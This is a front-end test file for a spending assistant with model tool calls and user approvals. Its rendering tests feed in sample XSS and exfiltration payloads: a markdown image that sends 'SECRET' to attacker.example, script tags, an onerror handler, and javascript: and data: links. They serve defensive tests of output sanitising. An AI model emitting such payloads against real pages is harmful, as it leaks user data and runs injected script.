import { type Client, newGrantToken } from '@txnlab/zerosignal'
import type { ConnectResult } from '@txnlab/zerosignal/connect'
import {
  act,
  fireEvent,
  render,
  screen,
  waitFor,
  within,
} from '@testing-library/react'
import userEvent from '@testing-library/user-event'

import { App } from '../../App'
import { createChat } from '../../assistant'
import type { Chat, ChatState, ChatTurn } from '../../assistant'
import { createStore, searchTransactions } from '../../data'
import { GrantInUseError, errorLine } from '../../zs'
import type { AppGrant, AssistantModel, ToolAnswer } from '../../zs'
import type { askWithTools } from '../../zs'
import { clearHighlights, isHighlighted } from '../highlight'
import { STARTERS } from './Conversation'
import { formatClock } from './format'
import type { SessionDeps, SlotReading } from './session'

const today = () => new Date(2026, 11, 10)

const tokenOf = (grantId: string) =>
  newGrantToken({ network: 'mainnet' }, grantId).token
const TOKEN = tokenOf('12')
const grant: AppGrant = { network: 'mainnet', token: TOKEN }

const models: AssistantModel[] = [
  {
    id: 'model-a',
    members: ['model-a'],
    inputUsdPer1m: 0.1,
    outputUsdPer1m: 0.4,
    contextWindow: 128_000,
    maxOutputTokens: 8_000,
    reasoning: false,
  },
  {
    id: 'model-b',
    members: ['model-b'],
    inputUsdPer1m: 0.2,
    outputUsdPer1m: 0.5,
    contextWindow: 128_000,
    maxOutputTokens: 8_000,
    reasoning: true,
  },
]

const approved = (grantToken = TOKEN): ConnectResult => ({
  kind: 'approved',
  network: 'mainnet',
  grantToken,
})

function answer(over: Partial<ToolAnswer> = {}): ToolAnswer {
  const cost = over.cost === undefined ? 2140 : over.cost
  const tokens =
    over.tokens === undefined
      ? { input: 14_212, output: 388, reasoning: 0 }
      : over.tokens
  return {
    settled: Promise.resolve({ cost, tokens }),
    text: 'Groceries, mostly.',
    citations: [],
    activity: [],
    lookups: [],
    cost: 2140,
    tokens: { input: 14_212, output: 388, reasoning: 0 },
    ended: 'answered',
    truncated: false,
    empty: false,
    error: null,
    ...over,
  }
}

type AskOptions = Parameters<typeof askWithTools>[1]

/** An `ask` the test answers by hand: each call waits for `resolve`. */
function controlledAsk() {
  const calls: { opts: AskOptions; resolve: (a: ToolAnswer) => void }[] = []
  const ask = ((_client: Client, opts: AskOptions) =>
    new Promise<ToolAnswer>((resolve) => {
      calls.push({ opts, resolve })
    })) as typeof askWithTools
  return { ask, calls }
}

function setup(over: Partial<SessionDeps> = {}) {
  const store = createStore({ storage: undefined, now: today })
  const { ask, calls } = controlledAsk()
  const client = { close: vi.fn(async () => {}) } as unknown as Client
  const deps: SessionDeps = {
    network: 'mainnet',
    openConnect: vi.fn(() => new Promise<ConnectResult>(() => {})),
    toAppGrant: (r) => ({ network: r.network, token: r.grantToken }),
    loadGrant: vi.fn(() => grant),
    saveGrant: vi.fn(() => true),
    forgetGrant: vi.fn(),
    startClient: vi.fn(async () => client),
    stopClient: vi.fn(async () => {}),
    waitForGrant: vi.fn(async () => {}),
    loadModels: vi.fn(async () => ({ choices: models, default: models[0] })),
    readBalance: vi.fn(async () => 4_213_870n),
    readSlots: vi.fn(async () => ({ size: 2, open: 0, freeAt: null })),
    createChat: vi.fn((d) => createChat({ ...d, ask })),
    ...over,
  }
  const user = userEvent.setup()
  render(<App store={store} now={today} assistantDeps={deps} />)
  return { store, deps, calls, user, client }
}

const ready = () => screen.findByRole('button', { name: STARTERS[0] })
const question = () =>
  screen.getByRole('textbox', { name: 'Ask the assistant' })

async function ask(user: ReturnType<typeof userEvent.setup>, q: string) {
  await user.type(question(), `${q}{Enter}`)
}

/** jsdom has no matchMedia: this one says the screen is narrow. */
function narrowScreen() {
  window.matchMedia = (query: string) =>
    ({
      matches: query.includes('max-width'),
      media: query,
      addEventListener: () => {},
      removeEventListener: () => {},
    }) as unknown as MediaQueryList
}

afterEach(() => {
  clearHighlights()
  // @ts-expect-error jsdom has no matchMedia; one test adds it.
  delete window.matchMedia
})

describe('connecting', () => {
  it('explains itself and checks the amount before opening ZeroSignal', async () => {
    const { deps } = setup({ loadGrant: vi.fn(() => null) })
    expect(
      screen.getByRole('heading', { name: 'Ask about your spending' }),
    ).toBeInTheDocument()
    expect(screen.getByText(/USDC on Algorand mainnet/)).toBeInTheDocument()
    const amount = screen.getByRole('textbox', { name: 'Start with' })
    expect(amount).toHaveValue('0.50')

    fireEvent.change(amount, { target: { value: 'abc' } })
    fireEvent.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    expect(screen.getByRole('status')).toHaveTextContent(
      'Enter an amount in dollars, like 0.50.',
    )
    fireEvent.change(amount, { target: { value: '0' } })
    fireEvent.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    expect(screen.getByRole('status')).toHaveTextContent(
      'Enter an amount above zero.',
    )
    expect(deps.openConnect).not.toHaveBeenCalled()
  })

  it('opens ZeroSignal inside the click, before anything is awaited', () => {
    const { deps } = setup({ loadGrant: vi.fn(() => null) })
    fireEvent.change(screen.getByRole('textbox', { name: 'Start with' }), {
      target: { value: '2.5' },
    })
    // No await between the click and the assertion: a popup opened later
    // than this would be blocked by the browser.
    fireEvent.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    expect(deps.openConnect).toHaveBeenCalledTimes(1)
    expect(deps.openConnect).toHaveBeenCalledWith({
      appName: 'Spending',
      cap: 2_500_000n,
      signal: expect.any(AbortSignal),
    })
    expect(screen.getByRole('status')).toHaveTextContent(
      'Waiting for ZeroSignal…',
    )
    const button = screen.getByRole('button', { name: 'Connect ZeroSignal' })
    expect(button).toHaveAttribute('aria-disabled', 'true')
    // A second press while the window is open opens no second window.
    fireEvent.click(button)
    expect(deps.openConnect).toHaveBeenCalledTimes(1)
  })

  it.each([
    [{ kind: 'denied' }, 'You declined in ZeroSignal. Nothing was set up.'],
    [
      { kind: 'closed' },
      'The ZeroSignal window was closed before it answered. Nothing was set up.',
    ],
    [
      { kind: 'blocked' },
      'Your browser blocked the ZeroSignal window. Allow pop-ups for this page, then press Connect again.',
    ],
    [
      { kind: 'invalid', reason: 'wrong origin' },
      'ZeroSignal’s answer could not be used: wrong origin',
    ],
  ])('says what happened: %j', async (result, words) => {
    setup({
      loadGrant: vi.fn(() => null),
      openConnect: vi.fn(async () => result as ConnectResult),
    })
    fireEvent.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    await waitFor(() =>
      expect(screen.getByRole('status')).toHaveTextContent(words),
    )
    expect(
      screen.getByRole('button', { name: 'Connect ZeroSignal' }),
    ).toHaveAttribute('aria-disabled', 'false')
  })

  it('reports a failed connect', async () => {
    setup({
      loadGrant: vi.fn(() => null),
      openConnect: vi.fn(async () => {
        throw new Error('network down')
      }),
    })
    fireEvent.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    expect(
      await screen.findByText('Connecting failed: network down'),
    ).toBeInTheDocument()
  })

  it('saves an approved grant and starts the assistant', async () => {
    const { deps } = setup({
      loadGrant: vi.fn(() => null),
      openConnect: vi.fn(async () => approved()),
    })
    fireEvent.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    await ready()
    expect(deps.saveGrant).toHaveBeenCalledWith(grant)
    expect(deps.startClient).toHaveBeenCalledTimes(1)
    expect(
      screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
    ).toBeInTheDocument()
  })

  it('puts focus in the question box once connected', async () => {
    const { user } = setup({
      loadGrant: vi.fn(() => null),
      openConnect: vi.fn(async () => approved()),
    })
    await user.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    await ready()
    await waitFor(() => expect(question()).toHaveFocus())
  })

  it('warns when the browser would not keep the grant', async () => {
    setup({
      loadGrant: vi.fn(() => null),
      openConnect: vi.fn(async () => approved()),
      saveGrant: vi.fn(() => false),
    })
    fireEvent.click(screen.getByRole('button', { name: 'Connect ZeroSignal' }))
    expect(
      await screen.findByText(/would not save the connection/),
    ).toBeInTheDocument()
  })
})

describe('starting', () => {
  it('shows a start-up failure, and tries again', async () => {
    const client = { close: vi.fn() } as unknown as Client
    const { user, deps } = setup({
      startClient: vi
        .fn()
        .mockRejectedValueOnce(new Error('offline'))
        .mockResolvedValue(client),
    })
    expect(
      await screen.findByText('The assistant couldn’t start'),
    ).toBeInTheDocument()
    expect(
      screen.getByText('Something went wrong. Try again in a moment.'),
    ).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: 'Try again' }))
    await ready()
    expect(deps.startClient).toHaveBeenCalledTimes(2)
  })

  it('says when another tab runs the assistant, and offers Try again', async () => {
    const err = new GrantInUseError()
    setup({ startClient: vi.fn(async () => Promise.reject(err)) })
    const alert = await screen.findByRole('alert')
    expect(alert).toHaveTextContent(errorLine(err))
    expect(
      within(alert).getByRole('button', { name: 'Try again' }),
    ).toBeInTheDocument()
  })

  it('says so plainly when no model can be used', async () => {
    setup({ loadModels: vi.fn(async () => ({ choices: [], default: null })) })
    expect(
      await screen.findByText('No model is available right now'),
    ).toBeInTheDocument()
    expect(screen.getByText(/operators you picked/)).toHaveTextContent(
      'You can pick others in ZeroSignal → Settings → App accounts.',
    )
  })

  it('offers Connect again when the app is switched off', async () => {
    setup({ readBalance: vi.fn(async () => null) })
    expect(
      await screen.findByRole('heading', { name: 'This app is switched off' }),
    ).toBeInTheDocument()
    expect(
      screen.getByRole('button', { name: 'Set aside for this app: Off' }),
    ).toBeInTheDocument()
    expect(
      screen.queryByRole('textbox', { name: 'Ask the assistant' }),
    ).not.toBeInTheDocument()
  })
})

describe('a conversation', () => {
  it('a starter question sends through the chat', async () => {
    const { user, calls } = setup()
    await user.click(await ready())
    expect(calls).toHaveLength(1)
    expect(calls[0].opts.messages.at(-1)).toEqual({
      role: 'user',
      content: STARTERS[0],
    })
    expect(screen.getByText(STARTERS[0], { selector: '.question' }))
  })

  it('shows a running answer’s status and lookups', async () => {
    const { user, calls } = setup()
    await ready()
    await ask(user, 'Any double charges lately?')
    expect(screen.getByText('Finding a node…')).toBeInTheDocument()
    act(() =>
      calls[0].opts.onProgress?.({
        status: 'looking-up',
        text: '',
        activity: [
          { id: '1', kind: 'tool', label: 'Duplicate charges', state: 'done' },
          {
            id: '2',
            kind: 'web',
            label: 'Searched the web for “doordash double charge”',
            state: 'failed',
          },
          {
            id: '3',
            kind: 'web',
            label: 'Searching the web',
            state: 'running',
          },
        ],
      }),
    )
    expect(screen.getByText('Looking things up…')).toBeInTheDocument()
    const lookups = screen.getByRole('list', { name: 'Lookups' })
    const items = within(lookups).getAllByRole('listitem')
    expect(items[0]).toHaveTextContent(/^Duplicate charges done$/)
    expect(items[1]).toHaveTextContent(
      /^Searched the web for “doordash double charge” failed$/,
    )
    expect(items[2]).toHaveTextContent(/^Searching the web running$/)
    expect(within(lookups).queryByRole('link')).toBeNull()
  })

  it('renders a finished answer with its sources and what it cost', async () => {
    const { user, calls } = setup()
    await ready()
    await ask(user, 'Has any subscription gone up this year?')
    await act(async () =>
      calls[0].resolve(
        answer({
          text: 'Yes: **Netflix**[¹](<https://help.netflix.com/plans>) went up.\n\n<script>alert(1)</script>',
          citations: [
            { url: 'https://help.netflix.com/plans', title: 'Netflix plans' },
          ],
          activity: [
            { id: '1', kind: 'tool', label: 'Subscriptions', state: 'done' },
            {
              id: '2',
              kind: 'web',
              label: 'Searched the web for “netflix price”',
              state: 'done',
            },
          ],
        }),
      ),
    )
    expect(screen.getByText('Netflix', { selector: 'strong' }))
    const cite = screen.getByRole('link', { name: 'Source 1: Netflix plans' })
    expect(cite).toHaveAttribute('href', 'https://help.netflix.com/plans')
    expect(cite).toHaveAttribute('target', '_blank')
    expect(cite).toHaveAttribute('rel', 'noopener noreferrer')
    expect(document.querySelector('.answer-text script')).toBeNull()
    const sources = screen.getByText('Sources').parentElement!
    expect(sources).toHaveTextContent('Netflix plans')
    expect(sources).toHaveTextContent('help.netflix.com')

    expect(screen.getByText('$0.0021')).toBeInTheDocument()
    expect(screen.getByText('14,212 tokens in, 388 out')).toBeInTheDocument()
    const toggle = screen.getByRole('button', { name: '2 lookups' })
    expect(screen.queryByRole('list', { name: 'Lookups' })).toBeNull()
    await user.click(toggle)
    expect(screen.getByRole('list', { name: 'Lookups' })).toHaveTextContent(
      'netflix price',
    )
  })

  async function answered(text: string, over: Partial<ToolAnswer> = {}) {
    const { user, calls } = setup()
    await ready()
    await ask(user, 'Hi')
    await act(async () => calls[0].resolve(answer({ text, ...over })))
    return document.querySelector('.answer-text')!
  }

  it('loads no image the model writes, and shows its words', async () => {
    const text = await answered(
      'Look: ![your spending](https://attacker.example/p.png?d=SECRET) done',
    )
    expect(text.querySelector('img')).toBeNull()
    expect(text).toHaveTextContent('Look: your spending done')
    expect(text.innerHTML).not.toContain('attacker.example')
  })

  it('drops raw HTML, an image with a handler included', async () => {
    const text = await answered(
      'Hi <img src=x onerror="alert(1)"> there\n\n<img src="https://attacker.example/a.png">',
    )
    expect(text.querySelector('img')).toBeNull()
    expect(text.innerHTML).not.toContain('onerror')
  })

  it.each([
    ['javascript:', '[click me](javascript:alert(1))'],
    ['data:', '[click me](data:text/html,<script>alert(1)</script>)'],
    ['relative', '[click me](/settings)'],
    ['mailto:', '[click me](mailto:someone@example.com)'],
  ])('makes a %s link plain text', async (_kind, markdown) => {
    const text = await answered(`Go ${markdown} now`)
    expect(text.querySelector('a')).toBeNull()
    expect(text).toHaveTextContent('Go click me now')
  })

  it('a citation links to its source, whatever URL the model wrote', async () => {
    // A link with a title is not one `numberSources` renumbers, so the
    // model's own URL reaches the page beside a real source's number.
    const text = await answered(
      'Netflix went up[1](https://help.netflix.com/plans), says[¹](https://attacker.example/x "Netflix"), and[²](https://other.example/y "t").',
      {
        citations: [
          { url: 'https://help.netflix.com/plans', title: 'Netflix plans' },
        ],
      },
    )
    const cites = within(text as HTMLElement).getAllByRole('link', {
      name: 'Source 1: Netflix plans',
    })
    expect(cites).toHaveLength(2)
    for (const cite of cites) {
      expect(cite).toHaveAttribute('href', 'https://help.netflix.com/plans')
    }
    expect(text.innerHTML).not.toContain('attacker.example')
    // A number no source has is an ordinary link to where it says.
    const other = within(text as HTMLElement).getByRole('link', { name: '²' })
    expect(other).toHaveAttribute('href', 'https://other.example/y')
  })

  it('says when the cost isn’t known, and shows a problem', async () => {
    const { user, calls } = setup()
    await ready()
    await ask(user, 'Hi')
    await act(async () =>
      calls[0].resolve(
        answer({
          text: '',
          cost: null,
          tokens: null,
          ended: 'failed',
          error: new Error('boom'),
        }),
      ),
    )
    expect(screen.getByText('cost not known yet')).toBeInTheDocument()
    expect(
      screen.getByText('Something went wrong. Try again in a moment.'),
    ).toBeInTheDocument()
  })

  it('Stop ends the running answer', async () => {
    const { user, calls } = setup()
    await ready()
    await ask(user, 'Hi')
    await user.click(screen.getByRole('button', { name: 'Stop' }))
    expect(calls[0].opts.signal?.aborted).toBe(true)
    await act(async () =>
      calls[0].resolve(answer({ text: '', ended: 'stopped', cost: 0 })),
    )
    expect(screen.getByText('Stopped.')).toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Send' })).toBeInTheDocument()
  })

  it('a stopped answer that paid is read on, and its cost comes in', async () => {
    const { user, calls } = setup()
    await ready()
    await ask(user, 'Hi')
    await user.click(screen.getByRole('button', { name: 'Stop' }))
    let pay!: (c: { cost: number; tokens: null }) => void
    const settled = new Promise<{ cost: number; tokens: null }>(
      (r) => (pay = r),
    )
    await act(async () =>
      calls[0].resolve(
        answer({ text: 'Groc', ended: 'stopped', cost: null, settled }),
      ),
    )
    expect(screen.getByText('Stopped.')).toBeInTheDocument()
    expect(
      screen.getByText('still being paid for, in the background'),
    ).toBeInTheDocument()
    await user.type(question(), 'Next')
    expect(screen.getByRole('button', { name: 'Send' })).toBeEnabled()

    await act(async () => pay({ cost: 2140, tokens: null }))
    expect(screen.queryByText(/still being paid for/)).toBeNull()
    expect(screen.getByText('$0.0021')).toBeInTheDocument()
  })

  it('New chat empties the conversation', async () => {
    const { user, calls } = setup()
    await ready()
    await ask(user, 'Hi')
    await act(async () => calls[0].resolve(answer()))
    await user.click(screen.getByRole('button', { name: 'New chat' }))
    expect(await ready()).toBeInTheDocument()
    expect(screen.queryByText('Hi', { selector: '.question' })).toBeNull()
    await waitFor(() => expect(question()).toHaveFocus())
  })

  it('reads the model, web search and month on screen when a question is sent', async () => {
    const { user, calls } = setup()
    await ready()
    await user.click(screen.getByRole('switch', { name: 'Web search' }))
    await user.selectOptions(
      screen.getByRole('combobox', { name: /^Model/ }),
      'model-b',
    )
    await user.click(screen.getByRole('button', { name: 'Previous month' }))
    await ask(user, 'Hi')
    expect(calls[0].opts.web).toBe(true)
    expect(calls[0].opts.model.id).toBe('model-b')
    const system = calls[0].opts.messages[0]
    expect(system.role).toBe('system')
    expect(system.content).toContain('Month on screen: November 2026')

    await act(async () => calls[0].resolve(answer()))
    await user.click(screen.getByRole('switch', { name: 'Web search' }))
    await user.click(screen.getByRole('button', { name: 'Next month' }))
    await ask(user, 'Again')
    expect(calls[1].opts.web).toBe(false)
    expect(calls[1].opts.messages[0].content).toContain(
      'Month on screen: December 2026',
    )
  })

  it('Enter sends, Shift+Enter is a new line, and composing never sends', async () => {
    const { user, calls } = setup()
    await ready()
    await user.type(question(), 'a{Shift>}{Enter}{/Shift}b')
    expect(question()).toHaveValue('a\nb')
    fireEvent.keyDown(question(), { key: 'Enter', isComposing: true })
    expect(calls).toHaveLength(0)
    await user.type(question(), '{Enter}')
    expect(calls).toHaveLength(1)
    expect(question()).toHaveValue('')
  })
})

describe('approvals', () => {
  async function running() {
    const ctx = setup()
    await ready()
    await ask(ctx.user, 'Sort out my uncategorised transactions')
    const tool = (name: string) =>
      ctx.calls[0].opts.tools.find((t) => t.name === name)!
    return { ...ctx, tool }
  }

  it('files transactions once approved, and lights them up', async () => {
    const { store, user, tool, calls } = await running()
    const ids = searchTransactions(store.get(), {
      from: '2026-12-01',
      to: '2026-12-31',
      category: 'uncategorised',
    }).rows.map((t) => t.id)
    let done!: Promise<string>
    act(() => {
      done = tool('set_category').run(
        { transaction_ids: ids, category: 'Shopping' },
        calls[0].opts.signal,
      )
    })
    const card = screen.getByRole('region', {
      name: 'File 7 transactions under Shopping',
    })
    expect(within(card).getAllByRole('listitem')).toHaveLength(7)
    expect(card).toHaveTextContent('HARMON & VANCE LLP')
    expect(card).toHaveTextContent('$250.00')
    expect(card).toHaveTextContent('now Uncategorised')
    expect(
      screen.getByText(
        'Approval needed: File 7 transactions under Shopping. Approve or decline it in the assistant.',
      ),
    ).toBeInTheDocument()

    await user.click(within(card).getByRole('button', { name: 'Approve' }))
    expect(await done).toMatch(/^Done: 7 transactions filed under Shopping/)
    expect(screen.queryByRole('region', { name: /File 7/ })).toBeNull()
    const filed = store.get().transactions.filter((t) => ids.includes(t.id))
    expect(filed.map((t) => t.category)).toEqual(ids.map(() => 'Shopping'))
    expect(isHighlighted(ids[0])).toBe(true)
    expect(isHighlighted('category:Shopping')).toBe(true)
  })

  it('focus goes to the question box after Approve, not to the page', async () => {
    const { user, tool, calls } = await running()
    let done!: Promise<string>
    act(() => {
      done = tool('set_budget').run(
        { category: 'Dining', monthly_amount: 300 },
        calls[0].opts.signal,
      )
    })
    await user.click(screen.getByRole('button', { name: 'Approve' }))
    await done
    expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull()
    await waitFor(() => expect(question()).toHaveFocus())
  })

  it('a reset ends the conversation, and the card with it', async () => {
    const { store, user, tool, calls } = await running()
    const ids = store
      .get()
      .transactions.slice(0, 2)
      .map((t) => t.id)
    let done!: Promise<string>
    act(() => {
      done = tool('set_category').run(
        { transaction_ids: ids, category: 'Other' },
        calls[0].opts.signal,
      )
    })
    const settled = done.then(
      () => 'answered',
      () => 'aborted',
    )
    expect(screen.getByRole('button', { name: 'Approve' })).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: 'More' }))
    await user.click(screen.getByRole('button', { name: 'Reset sample data…' }))
    await user.click(screen.getByRole('button', { name: 'Reset' }))
    expect(calls[0].opts.signal?.aborted).toBe(true)
    expect(await settled).toBe('aborted')
    expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull()
    expect(
      screen.queryByText('Sort out my uncategorised transactions', {
        selector: '.question',
      }),
    ).toBeNull()
  })

  it('declining changes nothing', async () => {
    const { store, user, tool, calls } = await running()
    const before = store.get()
    let done!: Promise<string>
    act(() => {
      done = tool('set_budget').run(
        { category: 'Dining', monthly_amount: 300 },
        calls[0].opts.signal,
      )
    })
    const card = screen.getByRole('region', {
      name: 'Set the Dining budget to $300.00 a month',
    })
    expect(card).toHaveTextContent('Now $330.00 a month.')
    await user.click(within(card).getByRole('button', { name: 'Decline' }))
    expect(await done).toMatch(/declined/)
    expect(store.get()).toBe(before)
  })

  it('sets and removes a budget once approved', async () => {
    const { store, user, tool, calls } = await running()
    let done!: Promise<string>
    act(() => {
      done = tool('set_budget').run(
        { category: 'Dining', monthly_amount: null },
        calls[0].opts.signal,
      )
    })
    const card = screen.getByRole('region', {
      name: 'Remove the Dining budget',
    })
    await user.click(within(card).getByRole('button', { name: 'Approve' }))
    await done
    expect(store.get().budgets.some((b) => b.category === 'Dining')).toBe(false)
  })

  it('the closed sheet’s button shows that an approval is waiting', async () => {
    narrowScreen()
    const { calls, user, store } = setup()
    const toggle = screen.getByRole('button', { name: /^Assistant/ })
    await user.click(toggle)
    await ask(user, 'Sort it out')
    await user.click(screen.getByRole('button', { name: 'Close assistant' }))
    expect(toggle).toHaveAccessibleName('Assistant')

    const id = store.get().transactions[0].id
    act(() => {
      void calls[0].opts.tools
        .find((t) => t.name === 'set_category')!
        .run({ transaction_ids: [id], category: 'Other' }, calls[0].opts.signal)
        // Unmounting clears the chat, which aborts the wait for an answer.
        .catch(() => {})
    })
    expect(toggle).toHaveAccessibleName(
      'Assistant 1 change waiting for your approval',
    )
    expect(toggle).toHaveClass('has-attention')
    // The closed sheet is inert, so what a screen reader is told sits
    // outside it, and says where to go.
    const live = screen.getByText(/^Approval needed:/)
    expect(live).toHaveAttribute('aria-live', 'assertive')
    expect(live.closest('[inert]')).toBeNull()
    expect(live).toHaveTextContent(
      'Approval needed: File 1 transaction under Other. Open the assistant to approve or decline it.',
    )
  })

  it('Escape in the model list does not close the sheet', async () => {
    narrowScreen()
    const { user } = setup()
    await user.click(screen.getByRole('button', { name: /^Assistant/ }))
    await ready()
    const select = screen.getByRole('combobox', { name: /^Model/ })
    select.focus()
    await user.keyboard('{Escape}')
    expect(
      screen.getByRole('dialog', { name: 'Assistant' }),
    ).toBeInTheDocument()
    question().focus()
    await user.keyboard('{Escape}')
    expect(screen.queryByRole('dialog', { name: 'Assistant' })).toBeNull()
  })
})

describe('the balance chip', () => {
  it('shows the balance and the grant’s number, and never the token', async () => {
    const { user } = setup()
    await ready()
    await user.click(
      screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
    )
    expect(screen.getByText('Spending grant 12')).toBeInTheDocument()
    expect(document.body.innerHTML).not.toContain(TOKEN)
    // To the last unit, under the number: answers cost fractions of a cent.
    expect(screen.getByText('4.213870 USDC')).toBeInTheDocument()
  })

  it('Add money for the same grant keeps the conversation', async () => {
    const { user, deps, calls } = setup({
      openConnect: vi.fn(async () => approved()),
    })
    await ready()
    await ask(user, 'Hi')
    await act(async () => calls[0].resolve(answer()))
    await user.click(
      screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
    )
    await user.click(screen.getByRole('button', { name: 'Add money' }))
    expect(
      screen.getByText(/Set the balance you want this app to have/),
    ).toBeInTheDocument()
    vi.mocked(deps.readBalance).mockResolvedValue(9_000_000n)
    fireEvent.click(screen.getByRole('button', { name: 'Add money' }))
    expect(
      await screen.findByRole('button', {
        name: 'Set aside for this app: $9.00',
      }),
    ).toBeInTheDocument()
    expect(deps.startClient).toHaveBeenCalledTimes(1)
    expect(deps.stopClient).not.toHaveBeenCalled()
    expect(
      screen.getByText('Hi', { selector: '.question' }),
    ).toBeInTheDocument()
    expect(screen.queryByText(/Set the balance you want/)).toBeNull()
  })

  it('Add money opens ZeroSignal inside the click too', async () => {
    const { user, deps } = setup()
    await ready()
    await user.click(
      screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
    )
    await user.click(screen.getByRole('button', { name: 'Add money' }))
    fireEvent.change(screen.getByRole('textbox', { name: 'Balance to have' }), {
      target: { value: '3' },
    })
    fireEvent.click(screen.getByRole('button', { name: 'Add money' }))
    expect(deps.openConnect).toHaveBeenCalledTimes(1)
    expect(deps.openConnect).toHaveBeenCalledWith({
      appName: 'Spending',
      cap: 3_000_000n,
      signal: expect.any(AbortSignal),
    })
  })

  it('Cancel on the form puts focus back in the question box', async () => {
    const { user } = setup()
    await ready()
    await user.click(
      screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
    )
    await user.click(screen.getByRole('button', { name: 'Add money' }))
    await user.click(screen.getByRole('button', { name: 'Cancel' }))
    expect(screen.queryByRole('button', { name: 'Cancel' })).toBeNull()
    await waitFor(() => expect(question()).toHaveFocus())
  })

  it('a new grant restarts the session', async () => {
    const next = tokenOf('13')
    const { user, deps } = setup({
      openConnect: vi.fn(async () => approved(next)),
    })
    await ready()
    await user.click(
      screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
    )
    await user.click(screen.getByRole('button', { name: 'Add money' }))
    fireEvent.click(screen.getByRole('button', { name: 'Add money' }))
    await waitFor(() => expect(deps.startClient).toHaveBeenCalledTimes(2))
    expect(deps.stopClient).toHaveBeenCalledTimes(1)
    expect(vi.mocked(deps.startClient).mock.calls[1][0].token).toBe(next)
    await ready()
  })

  it('disconnects after asking', async () => {
    const { user, deps } = setup()
    await ready()
    await user.click(
      screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
    )
    await user.click(screen.getByRole('button', { name: 'Disconnect…' }))
    expect(screen.getByRole('alertdialog')).toHaveTextContent(
      'Disconnect ZeroSignal on this device?The money stays set aside for this app. Connect again to use it, or switch the app off in ZeroSignal → Settings → App accounts to get it back.',
    )
    await user.click(screen.getByRole('button', { name: 'Disconnect' }))
    expect(
      await screen.findByRole('heading', { name: 'Ask about your spending' }),
    ).toBeInTheDocument()
    expect(deps.forgetGrant).toHaveBeenCalled()
    expect(deps.stopClient).toHaveBeenCalled()
    expect(screen.getByRole('button', { name: 'Connect' })).toHaveFocus()
  })

  it('Connect, before a first grant, brings the form into view', async () => {
    const { user } = setup({ loadGrant: vi.fn(() => null) })
    const raf = vi
      .spyOn(window, 'requestAnimationFrame')
      .mockImplementation((cb) => {
        cb(0)
        return 0
      })
    await user.click(screen.getByRole('button', { name: 'Connect' }))
    expect(screen.getByRole('textbox', { name: 'Start with' })).toHaveFocus()
    raf.mockRestore()
  })
})

describe('lifecycle', () => {
  it('closes the client when the page unloads', async () => {
    const { client } = setup()
    await ready()
    window.dispatchEvent(
      new PageTransitionEvent('pagehide', { persisted: false }),
    )
    expect(client.close).toHaveBeenCalled()
  })

  it('keeps the client of a page kept for Back, and answers after it', async () => {
    const { client, deps, calls, user } = setup()
    await ready()
    window.dispatchEvent(
      new PageTransitionEvent('pagehide', { persisted: true }),
    )
    window.dispatchEvent(
      new PageTransitionEvent('pageshow', { persisted: true }),
    )
    expect(client.close).not.toHaveBeenCalled()
    expect(deps.stopClient).not.toHaveBeenCalled()
    await ask(user, 'Hi')
    expect(calls).toHaveLength(1)
    expect(vi.mocked(deps.createChat).mock.calls[0][0].client).toBe(client)
  })
})

/** A chat whose state the test sets by hand, for what the chat itself decides. */
function manualChat() {
  let state: ChatState = { turns: [], busy: false, paying: false }
  const listeners = new Set<() => void>()
  const chat: Chat = {
    get: () => state,
    subscribe(listener) {
      listeners.add(listener)
      return () => void listeners.delete(listener)
    },
    send: vi.fn(),
    stop: vi.fn(),
    clear: vi.fn(),
    idle: vi.fn(async () => {}),
    abort: vi.fn(),
  }
  const update = (change: Partial<ChatState>) =>
    act(() => {
      state = { ...state, ...change }
      for (const listener of [...listeners]) listener()
    })
  return { chat, update }
}

function stoppedTurn(costMicroUsdc: number | null): ChatTurn {
  return {
    id: 'turn-1',
    question: 'Hi',
    running: false,
    progress: null,
    result: {
      text: 'Groceries',
      sources: [],
      activity: [],
      costMicroUsdc,
      tokens: null,
      ended: 'stopped',
      truncated: false,
      empty: false,
      problem: 'Stopped.',
    },
  }
}

it('keeps the conversation and takes no question when the operators picked now serve no usable model', async () => {
  const loadModels = vi
    .fn<SessionDeps['loadModels']>()
    .mockResolvedValueOnce({ choices: models, default: models[0] })
    .mockResolvedValue({ choices: [], default: null })
  const { user, calls } = setup({
    loadModels,
    openConnect: vi.fn(async () => ({
      kind: 'approved' as const,
      network: grant.network,
      grantToken: grant.token,
    })),
  })
  await ready()
  await ask(user, 'Where does it go?')
  calls[0].resolve(answer())
  await screen.findByText('Groceries, mostly.')

  await user.click(
    screen.getByRole('button', { name: 'Set aside for this app: $4.21' }),
  )
  await user.click(screen.getByRole('button', { name: 'Add money' }))
  fireEvent.click(screen.getByRole('button', { name: 'Add money' }))
  await screen.findByText('No model is available right now')
  expect(screen.getByText('Groceries, mostly.')).toBeInTheDocument()
  expect(
    screen.queryByRole('textbox', { name: 'Ask the assistant' }),
  ).toBeNull()

  loadModels.mockResolvedValue({ choices: models, default: models[0] })
  await user.click(screen.getByRole('button', { name: 'Check again' }))
  await waitFor(() => expect(question()).toBeEnabled())
  expect(screen.queryByText('No model is available right now')).toBeNull()
})

describe('held ticket slots', () => {
  afterEach(() => vi.useRealTimers())

  const reading = (open: number, freeAt: number | null): SlotReading => ({
    size: 2,
    open,
    freeAt,
  })
  const BOTH =
    /^Questions are paused for nowEarlier answers were cut off before they could be paid for\. This app can have 2 open at a time, and both are held /
  const ONE = /^An earlier answer was cut off before it could be paid for\. /

  async function typed(user: ReturnType<typeof userEvent.setup>) {
    await user.type(question(), 'Hi')
    return screen.getByRole('button', { name: 'Send' })
  }

